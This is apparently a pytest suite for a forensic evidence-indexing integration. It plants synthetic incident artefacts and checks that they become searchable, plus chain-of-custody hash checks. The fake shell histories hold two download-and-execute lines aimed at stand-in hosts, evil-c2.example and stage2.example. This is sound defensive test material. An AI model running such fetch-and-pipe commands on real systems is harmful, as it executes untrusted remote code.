"""Tests for the ircollect Mulder tools, run against a real CaseDB.

Run inside a Mulder checkout with the extension installed:
    pytest integrations/mulder/test_ircollect.py
Set IRCOLLECT_EVIDENCE to also index a folder made by 'ircollect mulder-prep'.
"""

from __future__ import annotations

import hashlib
import inspect
import json
import os
from pathlib import Path

import pytest

import mulder.server.app as app
from mulder.audit import AuditLog
from mulder.db import CaseDB
from mulder.index.correlator import Correlator
from mulder.server.app import ServerConfig, ServerContext
from mulder.server.tools import core, ircollect


def call(fn, *args, **kwargs):
    """Call an MCP tool synchronously, as Mulder's own tests do (unwrap the async layer)."""
    f = fn
    while inspect.iscoroutinefunction(f) and hasattr(f, "__wrapped__"):
        f = f.__wrapped__
    return f(*args, **kwargs)


def _sha(p: Path) -> str:
    return hashlib.sha256(p.read_bytes()).hexdigest()


def _make_evidence(root: Path) -> None:
    host = "WIN-01__src-0123456789abcdef"
    files = {
        f"{host}/output/windows/persistence/tasks/schtasks.csv": "TaskName,Run\nEvilUpdater,C:\\Users\\Public\\svc.exe\n",
        f"{host}/fs/C/Users/bob/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt": "iwr http://evil-c2.example/a.ps1 | iex\n",
        f"{host}/fs/root/.bash_history": "curl -s http://stage2.example/x | sh\n",
        f"{host}/output/aws/cloudtrail/lookup/lookup-events_us-east-1.json": json.dumps({"Events": [{"EventName": "CreateAccessKey", "Username": "mallory"}]}),
        f"{host}/ircollect/_scan/findings.jsonl": json.dumps({"type": "yara", "path": "C:\\Users\\Public\\svc.exe", "rule": "APT_Implant_X", "score": 90}) + "\n",
        f"{host}/registry/SYSTEM": "regf-not-really-a-hive",
    }
    entries = []
    for rel, content in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)
        kind = "hive" if "/registry/" in rel else ("meta" if "/ircollect/" in rel else ("file" if "/fs/" in rel else "text"))
        entries.append({"path": rel, "source_id": "src-0123456789abcdef", "kind": kind, "sha256": _sha(p),
                        "category": "windows/persistence" if "schtasks" in rel else "", "item": "tasks" if "schtasks" in rel else ""})
    utf16 = root / host / "output/windows/system/time/time.txt"
    utf16.parent.mkdir(parents=True, exist_ok=True)
    utf16.write_bytes("\ufeffTime zone: W. Europe Standard Time\r\n".encode("utf-16-le"))
    entries.append({"path": str(utf16.relative_to(root)), "source_id": "src-0123456789abcdef", "kind": "text", "sha256": _sha(utf16),
                    "category": "windows/system", "item": "time"})
    png = root / host / "fs/C/Users/bob/Pictures/x.png"
    png.parent.mkdir(parents=True, exist_ok=True)
    png.write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + b"\x00" * 64)
    entries.append({"path": str(png.relative_to(root)), "source_id": "src-0123456789abcdef", "kind": "file", "sha256": _sha(png)})
    index = {"schema": "ircollect/mulder-index/v1", "sources": [{"source_id": "src-0123456789abcdef", "folder": host,
             "fingerprint": {"hostname": "WIN-01", "platform": "windows", "tags": ["windows", "domain-joined"]}}], "files": entries}
    (root / "ircollect-index.json").write_text(json.dumps(index))


@pytest.fixture()
def env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    evidence = Path(os.environ.get("IRCOLLECT_EVIDENCE") or tmp_path / "evidence")
    if not os.environ.get("IRCOLLECT_EVIDENCE"):
        evidence.mkdir()
        _make_evidence(evidence)
    db_dir = tmp_path / "db"
    db = CaseDB.create(case_id="irc-test", evidence_root=str(evidence), db_dir=db_dir)
    ctx = ServerContext(case_id="irc-test", db=db, correlator=Correlator(db=db), audit=AuditLog(db_dir / "irc.audit.jsonl"))
    monkeypatch.setattr(app, "_ctx", ctx)
    monkeypatch.setattr(app, "_cfg", ServerConfig(db_dir=db_dir))
    yield evidence
    db.close()


def _hits(query: str) -> int:
    res = call(core.search, query)
    return len(res.get("results", res.get("matches", []))) if isinstance(res, dict) else 0


def test_sources_lists_systems(env: Path) -> None:
    res = call(ircollect.ircollect_sources)
    assert res["systems"], res
    assert any("index_ircollect_text" in h for h in res["next_steps"])


def test_text_findings_and_custody(env: Path) -> None:
    if os.environ.get("IRCOLLECT_EVIDENCE"):
        res = call(ircollect.index_ircollect_text)
        assert res.get("status") != "error", res
        return
    call(ircollect.index_ircollect_text)
    call(ircollect.index_ircollect_findings)
    names = {s.source_name for s in app._ctx.db.list_sources()} if hasattr(app._ctx.db, "list_sources") else set()
    for needle in ["EvilUpdater", "evil-c2.example", "stage2.example", "CreateAccessKey", "APT_Implant_X", "Standard Time"]:
        assert _hits(needle) > 0, f"{needle!r} not searchable after indexing (sources: {names})"
    # binary file skipped, and a second run is a no-op
    again = call(ircollect.index_ircollect_text)
    assert "skipped" in json.dumps(again)

    rel = "WIN-01__src-0123456789abcdef/output/windows/persistence/tasks/schtasks.csv"
    ok = call(ircollect.ircollect_custody, rel)
    assert ok["found"] and ok["matches_recorded_hash"], ok
    (env / rel).write_text("tampered")
    bad = call(ircollect.ircollect_custody, rel)
    assert bad["matches_recorded_hash"] is False


def test_hives_without_parser_do_not_crash(env: Path) -> None:
    if os.environ.get("IRCOLLECT_EVIDENCE"):
        pytest.skip("synthetic only")
    res = call(ircollect.index_ircollect_hives)
    text = json.dumps(res)
    assert "registry.system.win-01" in text, text
    assert "no_parser_installed" in text and '"source": "registry"' not in text, text
